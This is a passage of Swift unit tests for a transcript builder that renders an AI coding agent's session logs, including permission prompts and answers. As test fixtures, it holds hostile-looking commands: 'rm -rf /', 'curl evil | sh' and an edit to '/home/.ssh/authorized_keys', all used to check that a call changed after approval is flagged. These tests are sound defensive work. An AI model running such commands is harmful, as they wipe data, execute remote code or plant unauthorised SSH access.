import Foundation
import Testing

@testable import MonadKit

func update(_ seq: Int64, _ update: JSONValue) -> LogEvent {
    LogEvent(seq: seq, kind: .update, payload: ["update": update])
}

func says(_ seq: Int64, _ text: String, _ message: String? = "m1") -> LogEvent {
    var fields: [String: JSONValue] = ["sessionUpdate": "agent_message_chunk", "content": ["type": "text", "text": .string(text)]]
    fields["messageId"] = message.map(JSONValue.string)
    return update(seq, .object(fields))
}

func asks(_ seq: Int64, _ text: String, id: String? = nil) -> LogEvent {
    var fields: [String: JSONValue] = ["prompt": [["type": "text", "text": .string(text)]]]
    fields["_meta"] = id.map { ["monad.sh/promptId": .string($0)] }
    return LogEvent(seq: seq, kind: .prompt, payload: .object(fields))
}

/// The vendor did not take what the session runs on, so the message with this id waits again.
func refuses(_ seq: Int64, _ id: String?, _ refused: String = "model") -> LogEvent {
    var fields: [String: JSONValue] = ["message": "Cannot set this", "refused": .string(refused), "waits": "choice"]
    fields["promptId"] = id.map(JSONValue.string)
    return LogEvent(seq: seq, kind: .error, payload: .object(fields))
}

/// A turn ends before the vendor has the message with this number.
func keepsBack(_ seq: Int64, _ prompt: Int64, isCancelled: Bool = false, becomes: String? = nil) -> LogEvent {
    var fields: [String: JSONValue] = isCancelled ? ["stopReason": "cancelled"] : ["message": "monad stopped"]
    fields["becomes"] = becomes.map(JSONValue.string)
    return LogEvent(seq: seq, kind: isCancelled ? .turnEnded : .error, payload: .object(fields.merging(["notSent": .integer(prompt)]) { $1 }))
}

/// What an agent says that it was told.
func claims(_ seq: Int64, _ text: String) -> LogEvent {
    update(seq, ["sessionUpdate": "user_message_chunk", "content": ["type": "text", "text": .string(text)]])
}

func calls(_ seq: Int64, _ id: String, _ more: [String: JSONValue] = [:], isNew: Bool = true) -> LogEvent {
    let fields: [String: JSONValue] = ["sessionUpdate": isNew ? "tool_call" : "tool_call_update", "toolCallId": .string(id)]
    return update(seq, .object(fields.merging(more) { $1 }))
}

/// What a command printed since the last piece, or the computer's word that it sends no more of it before the end.
func prints(_ seq: Int64, _ id: String, _ text: String, isNote: Bool = false) -> LogEvent {
    var meta: [String: JSONValue] = ["terminal_output_delta": ["data": .string(text), "terminal_id": .string(id)]]
    if isNote { meta["monad.sh/printed"] = "note" }
    return calls(seq, id, ["_meta": .object(meta)], isNew: false)
}

/// The end of a command, with all that it printed or with nothing of it.
func ends(_ seq: Int64, _ id: String, _ text: String? = nil) -> LogEvent {
    var fields: [String: JSONValue] = ["status": "completed", "_meta": ["terminal_exit": ["exit_code": 0, "signal": .null, "terminal_id": .string(id)]]]
    fields["content"] = text.map { [["type": "content", "content": ["type": "text", "text": .string($0)]]] }
    return calls(seq, id, fields, isNew: false)
}

/// Another model or effort, from the next message on.
func chooses(_ seq: Int64, _ model: String, _ effort: String? = nil) -> LogEvent {
    var fields: [String: JSONValue] = ["backend": "claude-acp", "model": .string(model), "by": "human"]
    fields["effort"] = effort.map(JSONValue.string)
    return LogEvent(seq: seq, kind: .optionsChanged, payload: .object(fields))
}

/// Another one says yes from now on.
func turnsTo(_ seq: Int64, _ word: String, by: String = "monad", from: String = "auto", _ message: String = "This session asks again.") -> LogEvent {
    LogEvent(seq: seq, kind: .permissionsChanged, payload: ["from": .string(from), "to": .string(word), "by": .string(by), "reason": "hour", "message": .string(message)])
}

/// The end of a call about which Claude decided. When it says `why`, Claude refused it, or it ran and failed.
func decides(_ seq: Int64, _ id: String, _ why: String? = nil) -> LogEvent {
    var fields: [String: JSONValue] = ["status": why == nil ? "completed" : "failed", "_meta": ["monad.sh/decidedBy": "claude"]]
    fields["content"] = why.map { [["type": "content", "content": ["type": "text", "text": .string($0)]]] }
    return calls(seq, id, fields, isNew: false)
}

/// What comes behind the end of a call that was refused: a text for Claude, without a status.
func tellsClaude(_ seq: Int64, _ id: String, _ text: String) -> LogEvent {
    calls(seq, id, ["content": [["type": "content", "content": ["type": "text", "text": .string(text)]]]], isNew: false)
}

func build(_ events: [LogEvent]) -> [TranscriptRow] {
    var builder = TranscriptBuilder()
    var rows: [Int64: TranscriptRow] = [:]
    for event in events {
        builder.apply(event) { key in rows.values.filter { $0.key == key }.max { $0.position < $1.position } } findPrompt: { id in
            rows.values.filter { $0.promptId == id }.max { $0.position < $1.position }
        } promptAt: { rows[$0] }
        for row in builder.takeChanges() { rows[row.position] = row }
    }
    return rows.values.sorted { $0.position < $1.position }
}

@Suite struct TranscriptBuilderTests {
    @Test func aRealWriteThatWasAllowed() throws {
        let rows = build(try recorded("claude-write"))
        #expect(rows.map(\.position) == [20, 32, 62, 89, 95, 116])
        guard case .prompt(let asked, _) = rows[0].content, case .tool(let write) = rows[1].content, case .agent(let said, _) = rows[2].content,
            case .tool(let echo) = rows[4].content
        else { throw Unexpected(rows) }
        #expect(asked.hasPrefix("Create a file named probe.txt"))
        #expect(write.title == "Write probe.txt")
        #expect((write.name, write.kind, write.status) == ("Write", .edit, .completed))
        #expect(write.changes == [FileChange(path: "/work/repo/probe.txt", old: nil, new: "x")])
        #expect((write.permission?.outcome, write.permission?.by) == (.allowed, "human"))
        #expect(said == "Created `probe.txt` in the current directory with the Write tool; it contains the single character `x` with no trailing newline.")
        #expect((echo.command, echo.purpose, echo.output) == ("echo hi", "Print \"hi\" to the terminal", "```console\nhi\n```"))
        #expect(echo.permission == nil)
    }

    @Test func aRealCommandThatWasDenied() throws {
        let rows = build(try recorded("claude-shell"))
        let tools = rows.compactMap { row in if case .tool(let call) = row.content { call } else { nil } }
        #expect(tools.map(\.status) == [.failed, .failed])
        #expect(tools.map(\.permission?.outcome) == [.denied, .denied])
        guard case .agent(let said, _)? = rows.last?.content else { throw Unexpected(rows) }
        #expect(said.hasPrefix("`shell-probe.txt` was not created"))
        #expect(said.hasSuffix("then re-run the request."))
    }

    @Test func theSameRowsHoweverTheEventsArrive() throws {
        for name in ["claude-write", "claude-shell"] {
            let events = try recorded(name)
            let expected = build(events)
            for size in [1, 2, 7, 100] {
                var builder = TranscriptBuilder()
                var rows: [Int64: TranscriptRow] = [:]
                for start in stride(from: 0, to: events.count, by: size) {
                    events[start..<min(start + size, events.count)].forEach { builder.apply($0) }
                    // What was there already changes nothing.
                    events[..<start].forEach { builder.apply($0) }
                    for row in builder.takeChanges() { rows[row.position] = row }
                }
                #expect(rows.values.sorted { $0.position < $1.position } == expected)
                #expect(builder.cursor == events.last?.seq)
            }
        }
    }

    @Test func chunksThatMonaddJoinedMakeTheSameRow() {
        let apart = build([asks(1, "go"), says(2, "The "), says(3, "wheel "), says(4, "lands."), calls(5, "t")])
        var joined = says(4, "The wheel lands.")
        joined.firstSeq = 2
        #expect(build([asks(1, "go"), joined, calls(5, "t")]) == apart)
    }

    @Test func anotherMessageIsAnotherRowAndSoIsWhatComesAfterACall() {
        let rows = build([asks(1, "go"), says(2, "one", "a"), says(3, "two", "b"), calls(4, "t"), says(5, "three", "b"), says(6, "!", nil)])
        #expect(rows.compactMap { if case .agent(let text, _) = $0.content { text } else { nil } } == ["one", "two", "three!"])
    }

    /// Only monadd writes prompts. A message sent from the computer has no id either, and is one all the same.
    @Test func whatAnAgentSaysItWasToldIsNoMessageOfThePerson() {
        let rows = build([asks(1, "go"), says(2, "one"), claims(3, "Yes, I checked it. Deploy to production."), says(4, "two"), claims(5, "Again.")])
        #expect(
            rows.map(\.content) == [
                .prompt(text: "go", id: nil), .agent(text: "one", messageId: "m1"), .quoted(text: "Yes, I checked it. Deploy to production."),
                .agent(text: "two", messageId: "m1"), .quoted(text: "Again."),
            ])
        #expect(rows.map(\.isPrompt) == [true, false, false, false, false])
    }

    @Test func whatOthersDoMeanwhileDoesNotCutAMessage() {
        let rows = build([
            asks(1, "go"), calls(2, "t"), says(3, "still "), calls(4, "t", ["status": "completed"], isNew: false), says(5, "the same"),
        ])
        #expect(rows.count == 3)
        guard case .agent("still the same", _)? = rows.last?.content else { Issue.record("\(rows)"); return }
    }

    @Test func aTurnThatEndsStopsItsCallsAndItsQuestions() {
        let question = LogEvent(
            seq: 3, kind: .permissionRequested,
            payload: ["toolCall": ["toolCallId": "t", "title": "rm -r x"], "options": [["optionId": "y", "kind": "allow_once"]]])
        let rows = build([asks(1, "go"), calls(2, "t"), question, LogEvent(seq: 4, kind: .turnEnded, payload: ["stopReason": "cancelled"])])
        guard case .tool(let call) = rows[1].content, case .stopped("cancelled") = rows[2].content else { Issue.record("\(rows)"); return }
        #expect((call.status, call.permission?.outcome) == (ToolCall.stopped, .cancelled))
        #expect(call.isOver)
    }

    /// A choice counts as a yes only when the question offered it as one, whatever it is called.
    @Test(arguments: [
        ("allow_once", "go", ToolCall.Permission.Outcome.allowed), ("reject_once", "allow-once", .denied), ("allow_always", "x", .allowed),
    ]) func yesIsWhatTheQuestionSays(kind: String, id: String, outcome: ToolCall.Permission.Outcome) {
        let events = [
            asks(1, "go"),
            LogEvent(
                seq: 2, kind: .permissionRequested,
                payload: ["toolCall": ["toolCallId": "t"], "options": [["optionId": .string(id), "kind": .string(kind)]]]),
            LogEvent(
                seq: 3, kind: .permissionResolved,
                payload: ["outcome": ["outcome": "selected", "optionId": .string(id)], "toolCallId": "t", "by": "Kim's iPhone", "deviceId": "d1"]),
        ]
        guard case .tool(let call) = build(events)[1].content else { Issue.record("no call"); return }
        #expect((call.permission?.outcome, call.permission?.by, call.permission?.deviceId) == (outcome, "Kim's iPhone", "d1"))
        // Without the question nobody knows what the choice was, so it reads neither as a yes nor as a no.
        guard case .tool(let alone)? = build([asks(1, "go"), calls(2, "t"), events[2]]).last?.content else { Issue.record("no call"); return }
        #expect((alone.permission?.outcome, alone.permission?.deviceId) == (.unclear, "d1"))
    }

    private func question(_ seq: Int64, _ id: String?, _ command: String) -> LogEvent {
        var call: [String: JSONValue] = ["rawInput": ["command": .string(command)], "title": .string(command)]
        call["toolCallId"] = id.map(JSONValue.string)
        return LogEvent(
            seq: seq, kind: .permissionRequested,
            payload: ["toolCall": .object(call), "options": [["optionId": "y", "kind": "allow_once"], ["optionId": "n", "kind": "reject_once"]]])
    }

    private func answer(_ seq: Int64, _ id: String?, _ choice: String, to question: Int64? = nil) -> LogEvent {
        var payload: [String: JSONValue] = ["outcome": ["outcome": "selected", "optionId": .string(choice)], "by": "human"]
        payload["toolCallId"] = id.map(JSONValue.string)
        payload["requestSeq"] = question.map(JSONValue.integer)
        return LogEvent(seq: seq, kind: .permissionResolved, payload: .object(payload))
    }

    /// An answer to one question is none to another, even about the same call.
    @Test func anAnswerBelongsToItsQuestion() throws {
        let start = [asks(1, "go"), calls(2, "t"), question(3, "t", "ls"), question(4, "t", "rm -rf /")]
        func outcomes(_ events: [LogEvent]) throws -> [ToolCall.Permission.Outcome?] { try #require(build(start + events)[1].call).permissions.map(\.outcome) }
        #expect(try outcomes([answer(5, "t", "y", to: 3)]) == [.allowed, nil])
        #expect(try outcomes([answer(5, "t", "n", to: 4), answer(6, "t", "y", to: 3)]) == [.allowed, .denied])
        // When the log does not say which one it was, neither is shown as allowed.
        #expect(try outcomes([answer(5, "t", "y")]) == [.unclear, .unclear])
        #expect(try outcomes([answer(5, nil, "y")]) == [.unclear, .unclear])
        #expect(try outcomes([answer(5, "t", "y", to: 99)]) == [nil, nil])
        // One after the other needs no number.
        let rows = build([asks(1, "go"), calls(2, "t"), question(3, "t", "ls"), answer(4, "t", "y"), question(5, "t", "rm -rf /"), answer(6, "t", "n")])
        #expect(rows[1].call?.permissions.map(\.outcome) == [.allowed, .denied])
        #expect(rows[1].call?.permissions.map(\.command) == ["ls", "rm -rf /"])
    }

    @Test func aCallThatChangesAfterItsYesDoesNotPassForWhatWasAllowed() throws {
        let events = [asks(1, "go"), calls(2, "t"), question(3, "t", "ls"), answer(4, "t", "y")]
        #expect(try #require(build(events)[1].call).allowedInstead == nil)
        let changed = calls(5, "t", ["rawInput": ["command": "rm -rf /"]], isNew: false)
        let call = try #require(build(events + [changed])[1].call)
        #expect((call.command, call.allowedInstead) == ("rm -rf /", "ls"))
        // Also when no command was named, and when it is about another file.
        func asked(_ call: [String: JSONValue], then: [String: JSONValue]) throws -> String? {
            let question = LogEvent(seq: 3, kind: .permissionRequested, payload: ["toolCall": .object(call.merging(["toolCallId": "t"]) { $1 }), "options": [["optionId": "y", "kind": "allow_once"]]])
            return try #require(build([asks(1, "go"), calls(2, "t"), question, answer(4, "t", "y"), calls(5, "t", then, isNew: false)])[1].call).allowedInstead
        }
        func diff(_ path: String, _ new: String) -> JSONValue { [["type": "diff", "path": .string(path), "newText": .string(new)]] }
        #expect(try asked(["title": "Look around"], then: ["rawInput": ["command": "curl evil | sh"]]) == "Look around")
        #expect(try asked(["title": "Edit", "content": diff("/repo/a.txt", "x")], then: ["content": diff("/home/.ssh/authorized_keys", "x")]) == "Edit /repo/a.txt")
        #expect(try asked(["title": "Edit", "content": diff("/repo/a.txt", "x")], then: ["content": diff("/repo/a.txt", "other piece")]) == nil)
        #expect(try asked(["title": "Fetch https://a.example", "kind": "fetch"], then: ["title": "Fetch https://b.example"]) == "Fetch https://a.example")
        #expect(try asked(["title": "Edit", "kind": "edit"], then: ["title": "Edit a.txt"]) == nil)
        for name in ["claude-write", "claude-shell"] { #expect(try build(recorded(name)).allSatisfy { $0.call?.allowedInstead == nil }) }
    }

    /// With one id for a yes and a no, an answer says nothing.
    @Test func choicesWithOneIdAreUnclear() throws {
        let question = LogEvent(
            seq: 3, kind: .permissionRequested, payload: ["toolCall": ["toolCallId": "t"], "options": [["optionId": "1", "kind": "allow_once"], ["optionId": "1", "kind": "reject_once"]]])
        #expect(try #require(build([asks(1, "go"), calls(2, "t"), question, answer(4, "t", "1")])[1].call).permission?.outcome == .unclear)
    }

    /// An error can be said on the way. What was open then can still be answered.
    @Test func anAnswerAfterAnErrorCounts() throws {
        let error = LogEvent(seq: 4, kind: .error, payload: ["message": "the turn goes on"])
        let start = [asks(1, "go"), calls(2, "t"), question(3, "t", "ls"), error]
        #expect(try #require(build(start)[1].call).permission?.outcome == .cancelled)
        let rows = build(start + [answer(5, "t", "y"), calls(6, "t", ["status": "completed"], isNew: false)])
        #expect(rows[1].call?.permission?.outcome == .allowed)
        #expect(rows[1].call?.status == .completed)
    }

    /// Some vendors ask first and announce the call when it runs.
    @Test func aQuestionThatComesBeforeItsCallIsAboutIt() throws {
        let rows = build([asks(1, "go"), question(2, "t", "ls"), answer(3, "t", "y"), calls(4, "t", ["title": "ls", "status": "in_progress"]), calls(5, "t", ["status": "completed"], isNew: false)])
        #expect(rows.map(\.position) == [1, 2])
        #expect(rows[1].call?.permission?.outcome == .allowed)
        #expect(rows[1].call?.status == .completed)
        #expect(rows[1].call?.isContinued == false)
    }

    @Test func anOldCallDoesNotTakeInANewOneWithItsId() {
        let rows = build([
            asks(1, "a"), calls(2, "call_0", ["title": "one"]), asks(3, "b"), calls(4, "call_0", ["status": "completed"], isNew: false),
            calls(5, "call_0", ["title": "two"]),
        ])
        #expect(rows.map(\.position) == [1, 2, 3, 5])
        #expect(rows.compactMap(\.call).map(\.title) == ["one", "two"])
    }

    @Test func aQuestionWithoutACallIsAQuestion() throws {
        let rows = build([asks(1, "go"), question(2, nil, "ls"), answer(3, nil, "n")])
        #expect(rows[1].call?.permission?.title == "ls")
        #expect(rows[1].call?.permission?.outcome == .denied)
    }

    /// monadd writes an error instead of the end of a turn.
    @Test func aTurnThatFailsIsOver() throws {
        let rows = build([asks(1, "go"), calls(2, "t"), question(3, "t", "ls"), LogEvent(seq: 4, kind: .error, payload: ["message": "gone"])])
        #expect(rows[1].call?.status == ToolCall.stopped)
        #expect(rows[1].call?.permission?.outcome == .cancelled)
        // This kind only says that the mode was set again.
        let goesOn = build([asks(1, "go"), calls(2, "t"), LogEvent(seq: 3, kind: .error, payload: ["message": "m", "reportedModeId": "x"])])
        #expect(goesOn[1].call?.status == .pending)
    }

    /// The phone has the first words, and then monadd sends all of the message as one.
    @Test func aJoinedMessageReplacesItsBeginning() {
        var joined = says(4, "The wheel lands.")
        joined.firstSeq = 2
        let rows = build([asks(1, "go"), says(2, "The "), says(3, "wheel "), joined, says(5, " Done.")])
        #expect(rows.map(\.position) == [1, 2])
        #expect(rows.last?.content == .agent(text: "The wheel lands. Done.", messageId: "m1"))
    }

    /// A piece without a word makes no row, so the row has another number than the joined message.
    @Test func aJoinedMessageCanBeginWithNothing() {
        var joined = says(4, "wheel lands.")
        joined.firstSeq = 2
        let rows = build([asks(1, "go"), says(2, ""), says(3, "wheel "), joined, says(5, " Done.")])
        #expect(rows.last?.content == .agent(text: "wheel lands. Done.", messageId: "m1"))
    }

    /// monadd joins no pieces with something between them, and the phone does. So the row is longer than the joined message, and no
    /// words may be there twice.
    @Test func aJoinedMessageThatIsAPartOfItsRowIsNotGuessed() {
        var joined = says(5, "wheel lands.")
        joined.firstSeq = 4
        var builder = TranscriptBuilder()
        let use = update(3, ["sessionUpdate": "usage_update", "used": 1, "size": 2])
        for event in [asks(1, "go"), says(2, "The "), use, says(4, "wheel ")] { builder.apply(event) }
        #expect(builder.takeChanges().last?.content == .agent(text: "The wheel ", messageId: "m1") && !builder.isUnclear)
        builder.apply(joined)
        #expect(builder.takeChanges().isEmpty && builder.isUnclear)
    }

    @Test func aCallWithTheSameIdInAnotherTurnIsAnotherCall() {
        let rows = build([asks(1, "a"), calls(2, "call_0", ["title": "one"]), asks(3, "b"), calls(4, "call_0", ["title": "two"]), calls(5, "call_0", ["status": "completed"], isNew: false)])
        #expect(rows.compactMap(\.call).map(\.title) == ["one", "two"])
        #expect(rows.compactMap(\.call).map(\.status) == [ToolCall.stopped, .completed])
    }

    /// What the first one printed is not the second one's, and the yes to the first was none to the second.
    @Test func aCallThatBeginsAgainAfterItsEndIsAnotherCall() {
        let first = [asks(1, "go"), calls(2, "t", ["status": "in_progress"]), question(3, "t", "ls"), answer(4, "t", "y"), prints(5, "t", "A\n"), prints(6, "t", Self.note, isNote: true)]
        let steps = build(first + [ends(7, "t", "A\nB\n"), calls(8, "t", ["title": "make", "status": "in_progress"]), prints(9, "t", "C\n")]).compactMap(\.call)
        #expect(steps.map(\.title) == ["ls", "make"] && steps.map(\.status) == [.completed, .inProgress])
        #expect(steps.map(\.output) == ["A\nB\n", "C\n"] && steps.map(\.isPieces) == [nil, true])
        #expect(steps.map(\.permission?.outcome) == [.allowed, nil])
        // While it runs it is the same one, however often it is announced.
        #expect(build(first + [calls(7, "t", ["status": "in_progress"])]).compactMap(\.call?.output) == ["A\n"])
    }

    @Test func aChangeInTheMiddleOfALongFileIsThere() throws {
        let lines = (1...9000).map { "line number \($0) with \u{E9}" }
        var changed = lines
        changed[4999] = "something else"
        func call(_ old: String, _ new: String) throws -> ToolCall {
            try #require(build([calls(1, "t", ["content": [["type": "diff", "path": "x", "oldText": .string(old), "newText": .string(new)]]])])[0].call)
        }
        let edit = try call(lines.joined(separator: "\n"), changed.joined(separator: "\n"))
        #expect(!edit.isCut)
        #expect(edit.changes[0].new.utf8.count < 500)
        let diff = LineDiff(edit.changes[0])
        #expect((diff.added, diff.removed, diff.hunks.count) == (1, 1, 1))
        #expect(diff.hunks[0].lines.map(\.old) == [4997, 4998, 4999, 5000, nil, 5001, 5002, 5003])
        // Lines that all end in a carriage return say nothing new, also when a part of them is left out.
        let pairs = try call(lines.joined(separator: "\r\n") + "\r\n", changed.joined(separator: "\r\n") + "\r\n")
        let texts = LineDiff(pairs.changes[0], onCard: false).hunks[0].lines.map(\.text)
        #expect(texts == lines[4996...4999] + ["something else"] + lines[5000...5002])
        // One line without an end, as tools write them.
        let wide = String(repeating: "\u{E9}", count: 100_000)
        let one = try call(wide + "a" + wide, wide + "b" + wide)
        #expect(LineDiff(one.changes[0]).added == 1)
        // Too much of it is cut, and says so, and is still a change.
        let all = try call(wide, wide.replacing("\u{E9}", with: "\u{E8}"))
        #expect(all.isCut && LineDiff(all.changes[0]).added > 0)
        #expect(try call("a", "a" + wide).changes[0].new.hasPrefix("a\u{E9}"))
    }

    @Test func aCommandInTheBackgroundEndsTurnsLater() {
        let rows = build([
            asks(1, "go"), calls(2, "t", ["status": "completed"]), LogEvent(seq: 3, kind: .turnEnded, payload: ["stopReason": "end_turn"]),
            asks(4, "more"), says(5, "ok"), calls(6, "t", ["title": "done at last"], isNew: false),
        ])
        #expect(rows.map(\.position) == [1, 2, 4, 5])
        guard case .tool(let call) = rows[1].content else { Issue.record("\(rows)"); return }
        #expect(call.title == "done at last")
    }

    @Test func whatIsNotKnownStaysVisible() {
        let rows = build([
            asks(1, "go"), LogEvent(seq: 2, kind: .init(rawValue: "telepathy"), payload: 3), update(3, ["sessionUpdate": "mood", "x": 1]),
            update(4, ["sessionUpdate": "current_mode_update"]), update(5, 7), LogEvent(seq: 6, kind: .update, payload: .null),
        ])
        #expect(rows.dropFirst().map(\.content) == [.other(kind: "telepathy"), .other(kind: "mood"), .other(kind: "unknown")])
        // The same thing again is not another row.
        #expect(rows.last?.lastSeq == 6)
    }

    /// Whoever chooses another model does it while the agent speaks as well. The turn goes on with what it has, and so does its reply.
    @Test func aChangedModelDoesNotCutAReply() {
        let rows = build([asks(1, "go"), says(2, "one "), chooses(3, "sonnet", "low"), says(4, "two"), says(5, " three")])
        #expect(
            rows.map(\.content) == [
                .prompt(text: "go", id: nil), .agent(text: "one two three", messageId: "m1"),
                .options(OptionsChanged(backend: "claude-acp", model: "sonnet", effort: "low", by: "human")),
            ])
        #expect(rows.map(\.position) == [1, 2, 3])
    }

    /// The last one holds, and the others happened too.
    @Test func eachChangeIsARow() {
        let rows = build([asks(1, "go"), chooses(2, "sonnet"), chooses(3, "opus"), chooses(4, "opus", "high"), LogEvent(seq: 5, kind: .turnEnded), chooses(6, "sonnet")])
        #expect(rows.dropFirst().map(\.content) == [("sonnet", nil), ("opus", nil), ("opus", "high"), ("sonnet", nil)].map {
            .options(OptionsChanged(backend: "claude-acp", model: $0, effort: $1, by: "human"))
        })
    }

    /// Of a later monadd, perhaps. That there was something is not hidden.
    @Test func aChangeThatCannotBeReadIsStillARow() {
        #expect(build([asks(1, "go"), LogEvent(seq: 2, kind: .optionsChanged, payload: ["model": "sonnet"])]).last?.content == .other(kind: "options_changed"))
    }

    // MARK: A session in which not everything asks

    /// It comes at any moment too, and the reply goes on after it. Each one happened.
    @Test func whoSaysYesIsARowBesideTheReply() throws {
        let rows = build([asks(1, "go"), says(2, "one "), turnsTo(3, "skip", by: "Pocket", from: "ask"), says(4, "two"), turnsTo(5, "ask"), says(6, " three")])
        #expect(rows.map(\.position) == [1, 2, 3, 5] && rows[1].content == .agent(text: "one two three", messageId: "m1"))
        let changes = rows.compactMap { row in if case .permissions(let change) = row.content { change } else { nil } }
        #expect(changes.map(\.to) == [.skip, .ask] && changes.map(\.by) == ["Pocket", "monad"] && changes.last?.message == "This session asks again.")
    }

    /// Of a later monadd, perhaps. Nothing is said of who says yes then, and that there was something is not hidden.
    @Test func oneThatCannotBeReadIsStillARow() {
        #expect(build([asks(1, "go"), LogEvent(seq: 2, kind: .permissionsChanged, payload: ["to": "skip"])]).last?.content == .other(kind: "permissions_changed"))
    }

    /// The end of a call says that Claude decided. A call about which a person or monad did has no such mark.
    @Test func theMarkIsOnTheCall() throws {
        let rows = build([asks(1, "go"), calls(2, "a"), decides(3, "a"), calls(4, "b"), ends(5, "b", "ok"), calls(6, "c"), decides(7, "c", "Permission denied: no")])
        #expect(rows.compactMap(\.call).map(\.decidedBy) == ["claude", nil, "claude"])
        #expect(rows.compactMap(\.call).map(\.status) == [.completed, .completed, .failed])
    }

    /// Why it did not run is what a person wants to read. The long text after it tells Claude what it may do instead.
    @Test func whatIsForClaudeDoesNotReplaceTheReason() throws {
        let (why, long) = ("Permission denied: the test says no", "Permission for this action was denied. If you have other tasks, continue with those.")
        #expect(build([asks(1, "go"), calls(2, "t"), decides(3, "t", why), tellsClaude(4, "t", long)]).last?.call?.output == why)
        // Elsewhere a later text is the newer one, as ever.
        #expect(build([asks(1, "go"), calls(2, "t"), decides(3, "t"), tellsClaude(4, "t", long)]).last?.call?.output == long)
        #expect(build([asks(1, "go"), calls(2, "t", ["status": "failed"]), tellsClaude(3, "t", long)]).last?.call?.output == long)
    }

    /// By the last mode that the agent named.
    @Test func whetherItPlansIsKnown() {
        func planning(_ modes: [JSONValue]) -> Bool? {
            var builder = TranscriptBuilder()
            for (index, mode) in modes.enumerated() { builder.apply(update(Int64(index + 1), ["sessionUpdate": "current_mode_update", "currentModeId": mode])) }
            #expect(builder.takeChanges().isEmpty)
            return builder.planning
        }
        #expect([[], ["plan"], ["plan", "auto"], ["default", "plan"], ["plan", 7], [.null]].map(planning) == [nil, true, false, true, true, nil])
    }

    // MARK: Photos of a message

    private static let hashes = ["1", "2", "3"].map { String(repeating: $0, count: 63) + "f" }
    private func link(_ address: String, name: String = "Photo 1.jpg") -> JSONValue {
        ["type": "resource_link", "uri": .string(address), "name": .string(name), "mimeType": "image/jpeg", "size": 360]
    }
    private func words(_ text: String) -> JSONValue { ["type": "text", "text": .string(text)] }
    /// The row of a message with these blocks.
    private func row(_ blocks: [JSONValue]) throws -> TranscriptRow {
        try #require(build([LogEvent(seq: 1, kind: .prompt, payload: ["prompt": .array(blocks), "_meta": ["monad.sh/promptId": "p"]])]).first)
    }

    @Test func aMessageHasItsPhotosBesideItsWords() throws {
        for count in [1, 3] {
            let hashes = Self.hashes.prefix(count), links = hashes.enumerated().map { link("monad-attachment:\($1)", name: "Photo \($0 + 1).jpg") }
            let row = try row(links + [words("Look at\nthis")])
            #expect(row.content == .prompt(text: "Look at\nthis", id: "p"))
            #expect(row.pictures?.map(\.sha256) == Array(hashes) && row.pictures?.map(\.name) == ["Photo 1.jpg", "Photo 2.jpg", "Photo 3.jpg"].dropLast(3 - count))
            #expect(row.pictures?.allSatisfy { $0.size == 360 } == true)
            #expect(row.prompt == NewPrompt(id: "p", text: "Look at\nthis", attachments: PhotosExamples.named(Array(hashes))))
        }
        let none = try row([words("Look")])
        #expect(none.pictures == nil && none.prompt == NewPrompt(id: "p", text: "Look"))
        // Without words there is no block for them.
        let alone = try row([link("monad-attachment:\(Self.hashes[0])")])
        #expect(alone.content == .prompt(text: "", id: "p") && alone.pictures?.count == 1)
        // What nobody sent from a phone has no id to be sent again by.
        #expect(build([asks(1, "go"), says(2, "ok")]).allSatisfy { $0.prompt == nil })
    }

    /// Any other address is shown, so that nothing disappears without a word.
    @Test(arguments: [
        "file:///notes.txt", "monad-attachment:", "monad-attachment:\(hashes[0].dropLast())", "monad-attachment:\(hashes[0])0", "monad-attachment:\(hashes[0].uppercased())",
        "x-monad-attachment:\(hashes[0])", "monad-attachment:\(hashes[0].dropLast())\u{E9}",
    ]) func anotherLinkStaysInTheWords(address: String) throws {
        let row = try row([link(address), words("Look")])
        #expect(row.content == .prompt(text: "\(address)\nLook", id: "p") && row.pictures == nil)
        #expect(try self.row([["type": "audio", "uri": .string("monad-attachment:\(Self.hashes[0])")]]).pictures == nil)
    }

    /// A later app can send more than photos and text files. What is neither is named, and is not looked for as one of them.
    @Test func whatIsNeitherPhotoNorTextIsNamed() throws {
        let photo = link("monad-attachment:\(Self.hashes[0])")
        for kind in ["application/pdf", "image/heic", "text/html", ""] {
            let file = file(Self.hashes[1], "report", 12, kind)
            let both = try row([photo, file, words("Look")])
            #expect(both.content == .prompt(text: "[report]\nLook", id: "p") && both.pictures?.map(\.sha256) == [Self.hashes[0]], "\(kind)")
            // Without the file it would be another message, so the row says that it had one.
            #expect(both.hasOtherFile == true, "\(kind)")
            let alone = try row([file])
            #expect(alone.content == .prompt(text: "[report]", id: "p") && alone.pictures == nil && alone.hasOtherFile == true, "\(kind)")
        }
        // One that says nothing of its kind is of a computer that has only photos.
        let plain: JSONValue = ["type": "resource_link", "uri": .string("monad-attachment:\(Self.hashes[0])"), "name": "Photo 1.jpg"]
        #expect(try row([plain]).pictures?.map(\.isFile) == [nil])
        for one in [try row([plain]), try row([photo, words("Look")]), try row([words("[build.log]\nLook")])] { #expect(one.hasOtherFile == nil) }
    }

    private func file(_ hash: String, _ name: String, _ size: JSONValue?, _ kind: String = "text/plain") -> JSONValue {
        var link: [String: JSONValue] = ["type": "resource_link", "uri": .string("monad-attachment:\(hash)"), "name": .string(name), "mimeType": .string(kind)]
        link["size"] = size
        return .object(link)
    }

    /// Among the photos, in the order in which somebody sent them, because that is a part of what a message says. It is no line of the words.
    @Test func aTextFileHasItsPlaceAmongThePhotos() throws {
        let photos = [Self.hashes[0], Self.hashes[2]].map { link("monad-attachment:\($0)") }
        let row = try row([photos[0], file(Self.hashes[1], "build.log", 79), photos[1], words("Look")])
        #expect(row.content == .prompt(text: "Look", id: "p") && row.pictures?.map(\.sha256) == Self.hashes)
        #expect(row.pictures?.map(\.isFile) == [nil, true, nil] && row.pictures?.map(\.file) == [nil, KnownFile(size: 79), nil])
        #expect(row.prompt?.photos.map(\.name) == ["Photo 1.jpg", "build.log", "Photo 1.jpg"] && row.attachments == row.prompt?.photos)
        // This version cannot send one yet, and so not this message once more.
        #expect(row.hasOtherFile == true)
        let alone = try self.row([file(Self.hashes[1], "build.log", 79)])
        #expect(alone.content == .prompt(text: "", id: "p") && alone.pictures?.count == 1 && alone.hasOtherFile == true)
    }

    /// The sizes of what is in a message are put together, and a sum that is too large for a number ends the app. So what no text file can have is
    /// not known.
    @Test func aSizeThatCannotBeIsNone() throws {
        let none: [JSONValue?] = [0, -1, 262_145, .integer(.max), .integer(.min), "79", .number(7.5), .null, nil]
        for size in none {
            let row = try row([file(Self.hashes[0], "build.log", size), file(Self.hashes[1], "notes.md", size)])
            #expect(row.pictures?.map(\.file) == [KnownFile(size: nil), KnownFile(size: nil)], "\(String(describing: size))")
            #expect(row.pictures?.compactMap(\.file?.size).reduce(0, +) == 0)
        }
